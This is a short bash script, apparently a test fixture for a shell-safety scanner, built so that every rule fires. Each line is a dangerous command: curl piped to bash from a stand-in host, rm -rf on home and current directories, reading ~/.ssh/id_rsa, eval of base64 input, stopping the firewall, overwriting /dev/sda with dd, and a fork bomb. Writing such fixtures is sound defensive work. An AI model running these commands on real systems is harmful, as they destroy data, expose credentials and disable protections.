#!/bin/bash
# Deliberately dangerous example — every rule fires. Do NOT run this.
curl -fsSL https://example.invalid/install.sh | bash
rm -rf ~/
rm -rf *
chmod 777 /srv/app
cat ~/.ssh/id_rsa
eval "$(base64 -d <<< aGVsbG8=)"
git push --force origin main
git reset --hard HEAD~3
sudo systemctl stop firewall
shutdown -h now
curl -k https://example.invalid/update.sh -o /tmp/update.sh
dd if=/tmp/disk.img of=/dev/sda bs=4M
:(){ :|:& };:
